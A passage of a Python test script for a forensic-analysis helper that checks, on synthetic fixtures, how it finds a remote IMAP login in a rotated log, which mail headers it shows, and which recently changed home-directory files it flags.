fa.read_maybe_gz = lambda f: ("Jan 05 08:01:00 pc dovecot: imap-login: Login: user=<till2>, method=PLAIN, rip=10.20.30.40, lip=10.20.30.5, TLS\n"
                              "Jan 06 01:30:00 pc dovecot: imap-login: Login: user=<orders>, method=PLAIN, rip=192.0.2.200, lip=10.20.30.5, TLS\n")
eq("rotated mail log: the account of the login from away", ("s_rotated_log_ip", ["orders"]), solve(
    "The IMAP log got rotated, then compressed with gzip; one sign-in in it came from beyond the local network. Which user name? ( EXAMPLE: someone )"))
fa.files_under, fa.read_maybe_gz = _fu, _rg

# the evidence view of a saved message shows every header, the ones a question names among them
_m = fa.ev_mail_lines("Received: from relay.example (relay.example [192.0.2.44])\nFrom: Shop <s@shop.example>\nTo: a@b.example\n"
                      "X-Originating-IP: [203.0.113.70]\nSubject: Invoice 4471\nMIME-Version: 1.0\nContent-Type: text/plain\n\nhello\n")
eq("mail view: an X- header and Received are shown", (True, True), ("X-Originating-IP: [203.0.113.70]" in _m, any(l.startswith("Received: from relay.example") for l in _m)))
eq("mail view: the MIME headers are left out, the body stays", (False, True), (any(l.startswith("Content-Type") for l in _m), "  hello" in _m))

# the changed files of a home: a note written seconds after the account is shown, the skeleton copies are not
import tempfile as _tf
with _tf.TemporaryDirectory() as _h:
    os.makedirs(os.path.join(_h, "Documents"))
    for _n in (".profile", ".shrc", ".cshrc"):
        open(os.path.join(_h, _n), "w").write("# skeleton\n"); os.utime(os.path.join(_h, _n), (1000000, 1000000))
    open(os.path.join(_h, "Documents", "todo.txt"), "w").write("call the plumber on monday\n"); os.utime(os.path.join(_h, "Documents", "todo.txt"), (1000029, 1000029))
    open(os.path.join(_h, ".profile"), "a"); os.utime(os.path.join(_h, ".profile"), (1000000, 1000000))
    _c = fa.ev_changed_home_files(_h)
    eq("home view: a note 29 s after the account is read", True, os.path.join(_h, "Documents", "todo.txt") in _c)
    eq("home view: skeleton copies are not", False, any(p.endswith((".profile", ".shrc", ".cshrc")) for p in _c))

print("ok" if not fails else f"{fails} failure(s)")
sys.exit(1 if fails else 0)
